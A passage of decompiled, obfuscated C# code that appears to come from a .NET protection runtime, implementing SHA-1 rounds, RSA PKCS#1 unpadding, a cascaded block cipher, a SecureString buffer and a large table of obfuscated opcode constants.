			num5 += ((num6 << 5) | (num6 >> 27)) + _0008(num2, num3, num4) + _000E_2001[num7++] + 1518500249;
			num2 = (num2 << 30) | (num2 >> 2);
			num4 += ((num5 << 5) | (num5 >> 27)) + _0008(num6, num2, num3) + _000E_2001[num7++] + 1518500249;
			num6 = (num6 << 30) | (num6 >> 2);
			num3 += ((num4 << 5) | (num4 >> 27)) + _0008(num5, num6, num2) + _000E_2001[num7++] + 1518500249;
			num5 = (num5 << 30) | (num5 >> 2);
			num2 += ((num3 << 5) | (num3 >> 27)) + _0008(num4, num5, num6) + _000E_2001[num7++] + 1518500249;
			num4 = (num4 << 30) | (num4 >> 2);
		}
		for (int k = 0; k < 4; k++)
		{
			num6 += ((num2 << 5) | (num2 >> 27)) + _000E(num3, num4, num5) + _000E_2001[num7++] + 1859775393;
			num3 = (num3 << 30) | (num3 >> 2);
			num5 += ((num6 << 5) | (num6 >> 27)) + _000E(num2, num3, num4) + _000E_2001[num7++] + 1859775393;
			num2 = (num2 << 30) | (num2 >> 2);
			num4 += ((num5 << 5) | (num5 >> 27)) + _000E(num6, num2, num3) + _000E_2001[num7++] + 1859775393;
			num6 = (num6 << 30) | (num6 >> 2);
			num3 += ((num4 << 5) | (num4 >> 27)) + _000E(num5, num6, num2) + _000E_2001[num7++] + 1859775393;
			num5 = (num5 << 30) | (num5 >> 2);
			num2 += ((num3 << 5) | (num3 >> 27)) + _000E(num4, num5, num6) + _000E_2001[num7++] + 1859775393;
			num4 = (num4 << 30) | (num4 >> 2);
		}
		for (int l = 0; l < 4; l++)
		{
			num6 += (uint)((int)(((num2 << 5) | (num2 >> 27)) + _0006(num3, num4, num5) + _000E_2001[num7++]) + -1894007588);
			num3 = (num3 << 30) | (num3 >> 2);
			num5 += (uint)((int)(((num6 << 5) | (num6 >> 27)) + _0006(num2, num3, num4) + _000E_2001[num7++]) + -1894007588);
			num2 = (num2 << 30) | (num2 >> 2);
			num4 += (uint)((int)(((num5 << 5) | (num5 >> 27)) + _0006(num6, num2, num3) + _000E_2001[num7++]) + -1894007588);
			num6 = (num6 << 30) | (num6 >> 2);
			num3 += (uint)((int)(((num4 << 5) | (num4 >> 27)) + _0006(num5, num6, num2) + _000E_2001[num7++]) + -1894007588);
			num5 = (num5 << 30) | (num5 >> 2);
			num2 += (uint)((int)(((num3 << 5) | (num3 >> 27)) + _0006(num4, num5, num6) + _000E_2001[num7++]) + -1894007588);
			num4 = (num4 << 30) | (num4 >> 2);
		}
		for (int m = 0; m < 4; m++)
		{
			num6 += (uint)((int)(((num2 << 5) | (num2 >> 27)) + _000E(num3, num4, num5) + _000E_2001[num7++]) + -899497514);
			num3 = (num3 << 30) | (num3 >> 2);
			num5 += (uint)((int)(((num6 << 5) | (num6 >> 27)) + _000E(num2, num3, num4) + _000E_2001[num7++]) + -899497514);
			num2 = (num2 << 30) | (num2 >> 2);
			num4 += (uint)((int)(((num5 << 5) | (num5 >> 27)) + _000E(num6, num2, num3) + _000E_2001[num7++]) + -899497514);
			num6 = (num6 << 30) | (num6 >> 2);
			num3 += (uint)((int)(((num4 << 5) | (num4 >> 27)) + _000E(num5, num6, num2) + _000E_2001[num7++]) + -899497514);
			num5 = (num5 << 30) | (num5 >> 2);
			num2 += (uint)((int)(((num3 << 5) | (num3 >> 27)) + _000E(num4, num5, num6) + _000E_2001[num7++]) + -899497514);
			num4 = (num4 << 30) | (num4 >> 2);
		}
		_0003 += num2;
		_0002 += num3;
		_0005 += num4;
		_000F += num5;
		_0008_2001 += num6;
		_0006_2001 = 0;
		Array.Clear(_000E_2001, 0, 16);
	}

	private static void _0008(uint _0008, byte[] _000E, int _0006)
	{
		_000E[_0006] = (byte)(_0008 >> 24);
		_000E[_0006 + 1] = (byte)(_0008 >> 16);
		_000E[_0006 + 2] = (byte)(_0008 >> 8);
		_000E[_0006 + 3] = (byte)_0008;
	}

	private static uint _0008(byte[] _0008, int _000E)
	{
		return (uint)((_0008[_000E] << 24) | (_0008[_000E + 1] << 16) | (_0008[_000E + 2] << 8) | _0008[_000E + 3]);
	}

	public _0002_2000 _0008()
	{
		return new _0002_2000(this);
	}

	public void _000E(_0002_2000 _0008)
	{
		this._0008(_0008);
	}
}
internal sealed class _0002_2001 : _0003_2001
{
	private new int m__0008;

	public _0002_2001()
		: base(23)
	{
	}

	public new int _0008()
	{
		return this.m__0008;
	}

	public void _0008(int _0008)
	{
		this.m__0008 = _0008;
	}

	public override _0005 _0005_2008_2006_2000_0008(_0005 _0008)
	{
		base._0008(_0008._0008());
		if (_0008._0008() == 23)
		{
			this._0008(((_0002_2001)_0008)._0008());
			return this;
		}
		throw new ArgumentOutOfRangeException();
	}

	public override _0005 _0005_2008_2006_2000_0008()
	{
		_0002_2001 obj = new _0002_2001();
		obj._0008(this.m__0008);
		obj._0008(((_0005)this)._0008());
		return obj;
	}
}
internal sealed class _0002_2002 : _0003_2004, IDisposable
{
	private _0003_2005 m__0008;

	private byte[] m__000E;

	private readonly int _0006;

	private readonly int _0003;

	public _0002_2002(_0003_2005 _0008)
	{
		if (_0008 == null)
		{
			throw new ArgumentNullException();
		}
		if (_0008._0008())
		{
			throw new NotSupportedException();
		}
		this.m__0008 = _0008;
		this.m__000E = new byte[_0008._0003_2004_2008_2006_2000_000E()];
		_0006 = this._0008();
		_0003 = _000E();
	}

	private int _0008()
	{
		return this.m__0008._0003_2004_2008_2006_2000_0008();
	}

	private int _000E()
	{
		return this.m__0008._0003_2004_2008_2006_2000_000E() - 10;
	}

	[SpecialName]
	[CompilerGenerated]
	public int _0003_2004_2008_2006_2000_0008()
	{
		return _0006;
	}

	[SpecialName]
	[CompilerGenerated]
	public int _0003_2004_2008_2006_2000_000E()
	{
		return _0003;
	}

	public int _0003_2004_2008_2006_2000_0008(byte[] _0008, int _000E, int _0006, byte[] _0003, int _0002, RandomNumberGenerator _0005)
	{
		return this._0008(_0008, _000E, _0006, _0003, _0002, _0005);
	}

	private int _0008(byte[] _0008, int _000E, int _0006, byte[] _0003, int _0002, RandomNumberGenerator _0005)
	{
		int num = this.m__0008._0003_2004_2008_2006_2000_000E();
		byte[] array = this.m__000E;
		this.m__0008._0003_2004_2008_2006_2000_0008(_0008, _000E, _0006, array, 0, _0005);
		byte num2 = array[0];
		bool flag = num2 != 2;
		int num3 = _0002_2002._0008(num2, array, 0, num);
		num3++;
		if (flag || num3 < 10)
		{
			throw new InvalidOperationException(_0006_001A._0008(588425994));
		}
		int num4 = num - num3;
		Buffer.BlockCopy(array, num3, _0003, _0002, num4);
		return num4;
	}

	private static int _0008(byte _0008, byte[] _000E, int _0006, int _0003)
	{
		for (int i = _0006 + 1; i != _0006 + _0003; i++)
		{
			if (_000E[i] == 0)
			{
				return i;
			}
		}
		return -1;
	}

	public void Dispose()
	{
		if (this.m__0008 != null)
		{
			this.m__0008.Dispose();
			this.m__0008 = null;
		}
	}
}
internal sealed class _0002_2004 : _0003_2004
{
	private _000E_2007 _0008;

	private readonly int _000E;

	private readonly int _0006;

	public _0002_2004(bool _0008, _0002_2009 _000E)
	{
		this._0008 = new _000E_2007();
		this._0008._0008(_0008, _000E);
		this._000E = this._0008._0008();
		_0006 = this._0008._000E();
	}

	[SpecialName]
	[CompilerGenerated]
	public int _0003_2004_2008_2006_2000_0008()
	{
		return _000E;
	}

	[SpecialName]
	[CompilerGenerated]
	public int _0003_2004_2008_2006_2000_000E()
	{
		return _0006;
	}

	public int _0003_2004_2008_2006_2000_0008(byte[] _0008, int _000E, int _0006, byte[] _0003, int _0002, RandomNumberGenerator _0005)
	{
		_0005_200B obj = this._0008._0008(_0008, _000E, _0006);
		_0005_200B obj2 = this._0008._0008(obj);
		return this._0008._0008(obj2, _0003, _0002);
	}
}
[_0005_2000]
internal sealed class _0002_2005 : Attribute
{
}
internal sealed class _0002_2006 : _0006_2004
{
	private int m__0008;

	private byte[] m__000E;

	private long _0006;

	private int _0003;

	[SpecialName]
	[CompilerGenerated]
	public int _0006_2004_2008_2006_2000_0008()
	{
		return this.m__0008;
	}

	public void _0008(int _0008)
	{
		this.m__0008 = _0008;
	}

	[SpecialName]
	[CompilerGenerated]
	public byte[] _0006_2004_2008_2006_2000_0008()
	{
		return this.m__000E;
	}

	public void _0008(byte[] _0008)
	{
		this.m__000E = _0008;
	}

	[SpecialName]
	[CompilerGenerated]
	public long _0006_2004_2008_2006_2000_0008()
	{
		return _0006;
	}

	public void _0008(long _0008)
	{
		_0006 = _0008;
	}

	public int _0008()
	{
		return _0003;
	}

	public void _000E(int _0008)
	{
		_0003 = _0008;
	}
}
internal sealed class _0002_2007 : _0003_2007
{
	private new Array m__0008;

	private int[] _000E;

	public _0002_2007()
		: base(11)
	{
	}

	public new Array _0008()
	{
		return this.m__0008;
	}

	public void _0008(Array _0008)
	{
		this.m__0008 = _0008;
	}

	public new int[] _0008()
	{
		return _000E;
	}

	public void _0008(int[] _0008)
	{
		_000E = _0008;
	}

	[SpecialName]
	public override object _0003_2007_2008_2006_2000_0008()
	{
		return this._0008().GetValue(this._0008());
	}

	[SpecialName]
	public override void _0003_2007_2008_2006_2000_0008(object _0008)
	{
		this._0008().SetValue(_0008, this._0008());
	}

	public override _0005 _0005_2008_2006_2000_0008()
	{
		_0002_2007 obj = new _0002_2007();
		obj._0008(this._0008());
		obj._0008(this._0008());
		obj._0008(base._0008());
		((_0005)obj)._0008(((_0005)this)._0008());
		return obj;
	}

	public override _0005 _0005_2008_2006_2000_0008(_0005 _0008)
	{
		((_0005)this)._0008(_0008._0008());
		if (_0008._0008() == 11)
		{
			_0002_2007 obj = (_0002_2007)_0008;
			this._0008(obj._0008());
			this._0008(obj._0008());
			base._0008(((_0003_2007)obj)._0008());
			return this;
		}
		throw new ArgumentOutOfRangeException();
	}

	public override bool _0003_2007_2008_2006_2000_0008(_0003_2007 _0008)
	{
		_0002_2007 obj = (_0002_2007)_0008;
		if (this._0008() == obj._0008())
		{
			return _000F_200B._0008(this._0008(), obj._0008());
		}
		return false;
	}
}
internal sealed class _0002_2008 : SymmetricAlgorithm
{
	[Serializable]
	private sealed class _0008
	{
		public static readonly _0008 _0008 = new _0008();

		public static Comparison<SymmetricAlgorithm> _000E;

		internal int _0008(SymmetricAlgorithm _0008, SymmetricAlgorithm _000E)
		{
			return _000E.BlockSize.CompareTo(_0008.BlockSize);
		}
	}

	private sealed class _000E : ICryptoTransform, IDisposable
	{
		private readonly byte[] m__0008;

		private readonly byte[] m__000E;

		private readonly SymmetricAlgorithm[] _0006;

		private ICryptoTransform[] _0003;

		private readonly bool _0002;

		private readonly int _0005;

		public int InputBlockSize => _0005;

		public int OutputBlockSize => _0005;

		public bool CanTransformMultipleBlocks => true;

		public bool CanReuseTransform => true;

		public _000E(SymmetricAlgorithm[] _0008, byte[] _000E, byte[] _0006, bool _0003)
		{
			this.m__0008 = _000E;
			this.m__000E = _0006;
			this._0006 = _0008;
			_0002 = _0003;
			_0005 = _0008[_0008.Length - 1].BlockSize / 8;
		}

		public void Dispose()
		{
			if (_0003 != null)
			{
				ICryptoTransform[] array = _0003;
				for (int i = 0; i < array.Length; i++)
				{
					array[i]?.Dispose();
				}
				_0003 = null;
			}
		}

		private void _0008()
		{
			SymmetricAlgorithm[] array = _0006;
			int num = array.Length;
			if (_0003 == null)
			{
				ICryptoTransform[] array2 = new ICryptoTransform[num];
				int num2 = 0;
				for (int i = 0; i < num; i++)
				{
					SymmetricAlgorithm symmetricAlgorithm = array[i];
					int num3 = symmetricAlgorithm.KeySize / 8;
					byte[] array3 = new byte[num3];
					Buffer.BlockCopy(this.m__0008, num2, array3, 0, num3);
					num2 += num3;
					byte[] rgbIV = new byte[symmetricAlgorithm.BlockSize / 8];
					ICryptoTransform cryptoTransform = (_0002 ? symmetricAlgorithm.CreateEncryptor(array3, rgbIV) : symmetricAlgorithm.CreateDecryptor(array3, rgbIV));
					array2[i] = cryptoTransform;
				}
				_0003 = array2;
			}
		}

		public byte[] TransformFinalBlock(byte[] _0008, int _000E, int _0006)
		{
			byte[] array = new byte[_0006];
			TransformBlock(_0008, _000E, _0006, array, 0);
			return array;
		}

		public int TransformBlock(byte[] _0008, int _000E, int _0006, byte[] _0003, int _0002)
		{
			Buffer.BlockCopy(_0008, _000E, _0003, _0002, _0006);
			this._0008();
			if (this._0002)
			{
				this._0008(_0003, _0002, _0006);
			}
			else
			{
				this._000E(_0003, _0002, _0006);
			}
			return _0006;
		}

		private void _0008(byte[] _0008, int _000E, int _0006)
		{
			byte[] array = new byte[this.m__000E.Length];
			Buffer.BlockCopy(this.m__000E, 0, array, 0, array.Length);
			int num = 0;
			ICryptoTransform[] array2 = _0003;
			foreach (ICryptoTransform cryptoTransform in array2)
			{
				int inputBlockSize = cryptoTransform.InputBlockSize;
				int num2 = (_0006 - num) & ~(inputBlockSize - 1);
				int num3 = num + num2;
				for (int j = num; j < num3; j += inputBlockSize)
				{
					int num4 = j + _000E;
					_0002_2008._000E._0008(_0008, num4, array, 0, inputBlockSize);
					cryptoTransform.TransformBlock(_0008, num4, inputBlockSize, _0008, num4);
					Buffer.BlockCopy(_0008, num4, array, 0, inputBlockSize);
				}
				num = num3;
				if (num3 == _0006)
				{
					break;
				}
			}
		}

		private void _000E(byte[] _0008, int _000E, int _0006)
		{
			byte[] array = new byte[this.m__000E.Length];
			Buffer.BlockCopy(this.m__000E, 0, array, 0, array.Length);
			byte[] array2 = new byte[array.Length];
			int num = 0;
			ICryptoTransform[] array3 = _0003;
			foreach (ICryptoTransform cryptoTransform in array3)
			{
				int inputBlockSize = cryptoTransform.InputBlockSize;
				int num2 = (_0006 - num) & ~(inputBlockSize - 1);
				int num3 = num + num2;
				for (int j = num; j < num3; j += inputBlockSize)
				{
					int num4 = j + _000E;
					Buffer.BlockCopy(_0008, num4, array2, 0, inputBlockSize);
					cryptoTransform.TransformBlock(_0008, num4, inputBlockSize, _0008, num4);
					_0002_2008._000E._0008(_0008, num4, array, 0, inputBlockSize);
					Buffer.BlockCopy(array2, 0, array, 0, inputBlockSize);
				}
				num = num3;
				if (num3 == _0006)
				{
					break;
				}
			}
		}

		private static void _0008(byte[] _0008, int _000E, byte[] _0006, int _0003, int _0002)
		{
			for (int i = 0; i < _0002; i++)
			{
				_0008[_000E + i] ^= _0006[_0003 + i];
			}
		}
	}

	private readonly SymmetricAlgorithm[] m__0008;

	private readonly int m__000E;

	public override byte[] IV
	{
		get
		{
			return base.IV;
		}
		set
		{
			IVValue = (byte[])value.Clone();
		}
	}

	public _0002_2008(params SymmetricAlgorithm[] _0008)
	{
		_0008 = (SymmetricAlgorithm[])_0008.Clone();
		Array.Sort(_0008, _0002_2008._0008._0008._0008);
		this.m__0008 = _0008;
		int num = 0;
		SymmetricAlgorithm[] array = _0008;
		foreach (SymmetricAlgorithm symmetricAlgorithm in array)
		{
			num += symmetricAlgorithm.KeySize;
			symmetricAlgorithm.Mode = CipherMode.ECB;
			symmetricAlgorithm.Padding = PaddingMode.None;
		}
		BlockSizeValue = _0008[_0008.Length - 1].BlockSize;
		LegalBlockSizesValue = new KeySizes[1]
		{
			new KeySizes(BlockSizeValue, BlockSizeValue, 0)
		};
		KeySizeValue = num;
		LegalKeySizesValue = new KeySizes[1]
		{
			new KeySizes(num, num, 0)
		};
		this.m__000E = _0008[0].BlockSize;
		Mode = CipherMode.ECB;
		Padding = PaddingMode.None;
	}

	public int _0008()
	{
		return this.m__000E;
	}

	public override ICryptoTransform CreateDecryptor(byte[] _0008, byte[] _000E)
	{
		return this._0008(_0008, _000E, _0006: false);
	}

	public override ICryptoTransform CreateEncryptor(byte[] _0008, byte[] _000E)
	{
		return this._0008(_0008, _000E, _0006: true);
	}

	private ICryptoTransform _0008(byte[] _0008, byte[] _000E, bool _0006)
	{
		if (_0008.Length * 8 != KeySize)
		{
			throw new ArgumentException(_0006_001A._0008(588428699), _0006_001A._0008(588428723));
		}
		if (_000E.Length * 8 != this._0008())
		{
			throw new ArgumentException(_0006_001A._0008(588428728), _0006_001A._0008(588428369));
		}
		return new _000E(this.m__0008, _0008, _000E, _0006);
	}

	public override void GenerateIV()
	{
		throw new NotSupportedException();
	}

	public override void GenerateKey()
	{
		throw new NotSupportedException();
	}
}
internal sealed class _0002_2009
{
	private readonly bool m__0008;

	private readonly _0005_200B m__000E;

	private readonly _0005_200B _0006;

	public _0002_2009(bool _0008, _0005_200B _000E, _0005_200B _0006)
	{
		if (_000E == null)
		{
			throw new ArgumentNullException(_0006_001A._0008(588426130));
		}
		if (_0006 == null)
		{
			throw new ArgumentNullException(_0006_001A._0008(588426148));
		}
		this.m__0008 = _0008;
		this.m__000E = _000E;
		this._0006 = _0006;
	}

	public bool _0008()
	{
		return this.m__0008;
	}

	public _0005_200B _0008()
	{
		return this.m__000E;
	}

	public _0005_200B _000E()
	{
		return _0006;
	}
}
internal sealed class _0002_200A : _0003_200A, IDisposable
{
	private SecureString m__0008 = new SecureString();

	[SpecialName]
	public int _0003_200A_2008_2006_2000_0008()
	{
		return this.m__0008.Length;
	}

	public _0003_200A _0003_200A_2008_2006_2000_0008()
	{
		return new _0002_200A();
	}

	public void _0003_200A_2008_2006_2000_0008(int _0008, out byte _000E)
	{
		if (_0008 < 0 || _0008 >= this._0003_200A_2008_2006_2000_0008())
		{
			throw new ArgumentOutOfRangeException();
		}
		IntPtr intPtr = IntPtr.Zero;
		char c = '\0';
		try
		{
			intPtr = Marshal.SecureStringToGlobalAllocUnicode(this.m__0008);
			c = (char)Marshal.ReadInt16(intPtr, _0008 * 2);
			_000E = _0002_200A._0008(c, _0008);
		}
		finally
		{
			_000F_2006._0008(ref c);
			if (intPtr != IntPtr.Zero)
			{
				Marshal.ZeroFreeGlobalAllocUnicode(intPtr);
			}
		}
	}

	public void _0003_200A_2008_2006_2000_000E(int _0008, ref byte _000E)
	{
		int num = this.m__0008.Length;
		while (true)
		{
			if (num > _0008)
			{
				this.m__0008.SetAt(_0008, _0002_200A._0008(_000E, _0008));
				return;
			}
			if (num == _0008)
			{
				break;
			}
			this.m__0008.AppendChar(_0002_200A._0008(0, num));
			num++;
		}
		this.m__0008.AppendChar(_0002_200A._0008(_000E, num));
	}

	private static char _0008(byte _0008, int _000E)
	{
		return (char)(_0008 + 1);
	}

	private static byte _0008(char _0008, int _000E)
	{
		return (byte)(_0008 - 1);
	}

	public void _0003_200A_2008_2006_2000_0008()
	{
		this.m__0008.Clear();
	}

	public void Dispose()
	{
		this.m__0008.Dispose();
		this.m__0008 = null;
	}
}
internal sealed class _0002_200B
{
	public readonly _000F_2005 _000F_2004_2000 = new _000F_2005(-716185517, 11);

	public readonly _000F_2005 _0003_200B_2000 = new _000F_2005(115218070, 8);

	public readonly _000F_2005 _000F_2006 = new _000F_2005(-524869342, 11);

	public readonly _000F_2005 _0006_2000 = new _000F_2005(-515546296, 11);

	public readonly _000F_2005 _0008_2008 = new _000F_2005(-1242423130, 11);

	public readonly _000F_2005 _0008_2007 = new _000F_2005(-111653975, 11);

	public readonly _000F_2005 _0006_200B = new _000F_2005(304730806, 11);

	public readonly _000F_2005 _0006_2007_2000 = new _000F_2005(1414993860, 3);

	public readonly _000F_2005 _0006_2007 = new _000F_2005(2061798541, 11);

	public readonly _000F_2005 _0002_2003_2000 = new _000F_2005(-1486925890, 11);

	public readonly _000F_2005 _0005_2006_2007 = new _000F_2005(-491088305, 2);

	public readonly _000F_2005 _0006_2004_2000 = new _000F_2005(300426181, 2);

	public readonly _000F_2005 _0006_200B_2000 = new _000F_2005(1439802834, 11);

	public readonly _000F_2005 _0008_2004 = new _000F_2005(582733396, 11);

	public readonly _000F_2005 _0003_2009 = new _000F_2005(-1522756935, 12);

	public readonly _000F_2005 _0006_2005_2000 = new _000F_2005(-1347748656, 11);

	public readonly _000F_2005 _0002_2004_2007 = new _000F_2005(-1190119237, 2);

	public readonly _000F_2005 _000E_2002 = new _000F_2005(109083584, 11);

	public readonly _000F_2005 _0005_200A = new _000F_2005(1680233082, 11);

	public readonly _000F_2005 _000F_2000 = new _000F_2005(-890902072, 11);

	public readonly _000F_2005 _0002_200B_2000 = new _000F_2005(1172236308, 11);

	public readonly _000F_2005 _0005_2000 = new _000F_2005(-1905119119, 11);

	public readonly _000F_2005 _0002_2008 = new _000F_2005(-1207884563, 11);

	public readonly _000F_2005 _0006_200A_2000 = new _000F_2005(591202768, 2);

	public readonly _000F_2005 _0002_200A = new _000F_2005(-494174021, 11);

	public readonly _000F_2005 _0006_2008 = new _000F_2005(186038945, 11);

	public readonly _000F_2005 _000E_2001_2000 = new _000F_2005(-1621192668, 11);

	public readonly _000F_2005 _000E_2007_2000 = new _000F_2005(-1206664157, 11);

	public readonly _000F_2005 _000E_2000_2000 = new _000F_2005(-209245571, 2);

	public readonly _000F_2005 _0006_2009 = new _000F_2005(1214729326, 11);

	public readonly _000F_2005 _0002_2007_2000 = new _000F_2005(-1313782431, 2);

	public readonly _000F_2005 _0008_2007_2000 = new _000F_2005(1123019839, 11);

	public readonly _000F_2005 _000F_200A_2007 = new _000F_2005(-1814224478, 11);

	public readonly _000F_2005 _0005_200B_2000 = new _000F_2005(-203642129, 10);

	public readonly _000F_2005 _0006_200A_2007 = new _000F_2005(598899615, 2);

	public readonly _000F_2005 _0005_2002 = new _000F_2005(2098859387, 1);

	public readonly _000F_2005 _0003_2000_2000 = new _000F_2005(-1425722222, 11);

	public readonly _000F_2005 _000E_2001_2007 = new _000F_2005(494661352, 11);

	public readonly _000F_2005 _000E_2003 = new _000F_2005(-1474600093, 1);

	public readonly _000F_2005 _0003_2004_2000 = new _000F_2005(-1710655998, 11);

	public readonly _000F_2005 _0005_2001_2000 = new _000F_2005(1468548374, 11);

	public readonly _000F_2005 _000F_2000_2000 = new _000F_2005(-1360799457, 2);

	public readonly _000F_2005 _0005_2001 = new _000F_2005(1863176390, 11);

	public readonly _000F_2005 _0003_200A_2000 = new _000F_2005(-862325807, 1);

	public readonly _000F_2005 _0008_2001 = new _000F_2005(-1664147469, 2);

	public readonly _000F_2005 _0003_2006_2007 = new _000F_2005(-308568019, 11);

	public readonly _000F_2005 _0005 = new _000F_2005(-840470358, 11);

	public readonly _000F_2005 _000E_2004_2000 = new _000F_2005(967660552, 11);

	public readonly _000F_2005 _0002_2000 = new _000F_2005(-401782392, 2);

	public readonly _000F_2005 _0002_200B = new _000F_2005(-1364949754, 11);

	public readonly _000F_2005 _0006_2009_2000 = new _000F_2005(1428851033, 2);

	public readonly _000F_2005 _0003_2001_2007 = new _000F_2005(-117760181, 11);

	public readonly _000F_2005 _0003_2007 = new _000F_2005(-1430701345, 3);

	public readonly _000F_2005 _0008_2005_2000 = new _000F_2005(-1597574552, 11);

	public readonly _000F_2005 _0005_2006 = new _000F_2005(1228298492, 11);

	public readonly _000F_2005 _000F_2003_2000 = new _000F_2005(1795308830, 11);

	public readonly _000F_2005 _0008_2006_2007 = new _000F_2005(555394557, 9);

	public readonly _000F_2005 _0002_2005 = new _000F_2005(1767012480, 11);

	public readonly _000F_2005 _000F_2002 = new _000F_2005(-405817895, 11);

	public readonly _000F_2005 _0002_2009_2000 = new _000F_2005(788358871, 2);

	public readonly _000F_2005 _0005_2009 = new _000F_2005(354091439, 11);

	public readonly _000F_2005 _000E_2003_2007 = new _000F_2005(1810405234, 12);

	public readonly _000F_2005 _000F_2008 = new _000F_2005(-1557894120, 11);

	public readonly _000F_2005 _0006_2001_2000 = new _000F_2005(1866772216, 1);

	public readonly _000F_2005 _000E_2006_2000 = new _000F_2005(624878767, 11);

	public readonly _000F_2005 _0005_2008_2007 = new _000F_2005(-595137796, 11);

	public readonly _000F_2005 _000E_2006 = new _000F_2005(1865159936, 11);

	public readonly _000F_2005 _0002 = new _000F_2005(-759899112, 11);

	public readonly _000F_2005 _000E = new _000F_2005(-1822638182, 11);

	public readonly _000F_2005 _000F_2008_2007 = new _000F_2005(339269941, 1);

	public readonly _000F_2005 _000E_2006_2007 = new _000F_2005(575066314, 3);

	public readonly _000F_2005 _0003_2008 = new _000F_2005(2069657790, 11);

	public readonly _000F_2005 _0008_200A_2000 = new _000F_2005(-1283876893, 11);

	public readonly _000F_2005 _0008_2002_2000 = new _000F_2005(251226540, 2);

	public readonly _000F_2005 _0002_2009 = new _000F_2005(-679790698, 11);

	public readonly _000F_2005 _0005_2004 = new _000F_2005(2016168549, 11);

	public readonly _000F_2005 _0002_2005_2000 = new _000F_2005(-1988602182, 11);

	public readonly _000F_2005 _0005_2004_2000 = new _000F_2005(920912960, 2);

	public readonly _000F_2005 _000E_2004 = new _000F_2005(1525040354, 1);

	public readonly _000F_2005 _0006_2001 = new _000F_2005(-926113879, 11);

	public readonly _000F_2005 _000F = new _000F_2005(-319257995, 11);

	public readonly _000F_2005 _000F_2006_2007 = new _000F_2005(-1722031461, 11);

	public readonly _000F_2005 _000F_200A = new _000F_2005(821005945, 11);

	public readonly _000F_2005 _0008_2009 = new _000F_2005(1100826110, 12);

	public readonly _000F_2005 _000F_200B = new _000F_2005(-476836835, 11);

	public readonly _000F_2005 _000E_2004_2007 = new _000F_2005(2070863393, 2);

	public readonly _000F_2005 _0002_2008_2000 = new _000F_2005(-574179902, 2);

	public readonly _000F_2005 _0003 = new _000F_2005(-1678880718, 11);

	public readonly _000F_2005 _000E_200A_2007 = new _000F_2005(-629933505, 11);

	public readonly _000F_2005 _000F_2009_2000 = new _000F_2005(-498202707, 11);

	public readonly _000F_2005 _0006_2001_2007 = new _000F_2005(209510682, 4);

	public readonly _000F_2005 _000E_2008_2007 = new _000F_2005(733535168, 11);

	public readonly _000F_2005 _0008_2003_2000 = new _000F_2005(-1260116856, 11);

	public readonly _000F_2005 _000F_2006_2000 = new _000F_2005(1094522753, 1);

	public readonly _000F_2005 _0003_2007_2000 = new _000F_2005(179891405, 11);

	public readonly _000F_2005 _0008_2008_2000 = new _000F_2005(2056093880, 11);

	public readonly _000F_2005 _000F_2003 = new _000F_2005(-2102001036, 11);

	public readonly _000F_2005 _000F_2002_2000 = new _000F_2005(-474919033, 11);

	private bool _000E_200B_2000;

	public readonly _000F_2005 _0005_2001_2007 = new _000F_2005(540417220, 11);

	public readonly _000F_2005 _0006_2002 = new _000F_2005(-1807448790, 11);

	public readonly _000F_2005 _0002_2003 = new _000F_2005(-2100753401, 12);

	public readonly _000F_2005 _0006_2006_2000 = new _000F_2005(1265157183, 11);

	public readonly _000F_2005 _0008_2009_2000 = new _000F_2005(-1250984457, 2);

	public readonly _000F_2005 _0008_2001_2000 = new _000F_2005(1263576720, 11);

	public readonly _000F_2005 _0002_2008_2007 = new _000F_2005(-1983317707, 11);

	public readonly _000F_2005 _0006_2003_2000 = new _000F_2005(-1122375058, 11);

	public readonly _000F_2005 _000F_200A_2000 = new _000F_2005(554087934, 1);

	public readonly _000F_2005 _000F_2001_2000 = new _000F_2005(807872004, 11);

	public readonly _000F_2005 _000E_200B = new _000F_2005(1251202266, 11);

	public readonly _000F_2005 _0003_2004_2007 = new _000F_2005(894357390, 2);

	public readonly _000F_2005 _000F_2005_2000 = new _000F_2005(-849620394, 11);

	public readonly _000F_2005 _000E_2008_2000 = new _000F_2005(1172026705, 11);

	public readonly _000F_2005 _0003_2003 = new _000F_2005(1683250951, 11);

	public readonly _000F_2005 _0005_2005 = new _000F_2005(2079005143, 3);

	public readonly _000F_2005 _000E_200A_2000 = new _000F_2005(-496009807, 11);

	public readonly _000F_2005 _000F_200B_2000 = new _000F_2005(-944609475, 2);

	public readonly _000F_2005 _0005_2002_2000 = new _000F_2005(-68941727, 11);

	public readonly _000F_2005 _0005_200A_2007 = new _000F_2005(1415302247, 11);

	public readonly _000F_2005 _0008_2002 = new _000F_2005(880365969, 2);

	public readonly _000F_2005 _0005_2003_2007 = new _000F_2005(899580455, 3);

	public readonly _000F_2005 _0002_2001_2000 = new _000F_2005(637816944, 6);

	public readonly _000F_2005 _0005_2003 = new _000F_2005(1143768038, 11);

	public readonly _000F_2005 _0008_2006 = new _000F_2005(1116148397, 11);

	public readonly _000F_2005 _000F_2004_2007 = new _000F_2005(1018222548, 11);

	public readonly _000F_2005 _0008_2005 = new _000F_2005(-564750726, 11);

	public readonly _000F_2005 _0003_2006_2000 = new _000F_2005(488134718, 11);

	public readonly _000F_2005 _000E_2009 = new _000F_2005(-757117525, 2);

	public readonly _000F_2005 _0006_2008_2000 = new _000F_2005(-1627792317, 11);

	public readonly _000F_2005 _0003_2001 = new _000F_2005(1676566850, 11);

	public readonly _000F_2005 _0002_200A_2000 = new _000F_2005(-711467137, 11);

	public readonly _000F_2005 _0008 = new _000F_2005(740590170, 11);

	public readonly _000F_2005 _0003_200A_2007 = new _000F_2005(343530867, 11);

	public readonly _000F_2005 _0002_2002 = new _000F_2005(18046191, 0);

	public readonly _000F_2005 _000F_2009 = new _000F_2005(-451690414, 11);

	public readonly _000F_2005 _0002_2004 = new _000F_2005(-1132074536, 11);

	public readonly _000F_2005 _0002_2001 = new _000F_2005(-2004106709, 11);

	public readonly _000F_2005 _0003_2003_2007 = new _000F_2005(1481603856, 11);

	public readonly _000F_2005 _0008_2001_2007 = new _000F_2005(-1925268019, 11);

	public readonly _000F_2005 _000E_2009_2000 = new _000F_2005(2030414099, 1);

	public readonly _000F_2005 _0003_2008_2000 = new _000F_2005(-1112998651, 11);

	public readonly _000F_2005 _0002_2000_2000 = new _000F_2005(1219520314, 11);

	public readonly _000F_2005 _0002_2007 = new _000F_2005(2006971067, 11);

	public readonly _000F_2005 _0002_200A_2007 = new _000F_2005(-224425439, 2);

	public readonly _000F_2005 _0006_2003 = new _000F_2005(437089456, 11);

	public readonly _000F_2005 _0003_2006 = new _000F_2005(-1751528547, 2);

	public readonly _000F_2005 _0006_2005 = new _000F_2005(65438147, 11);

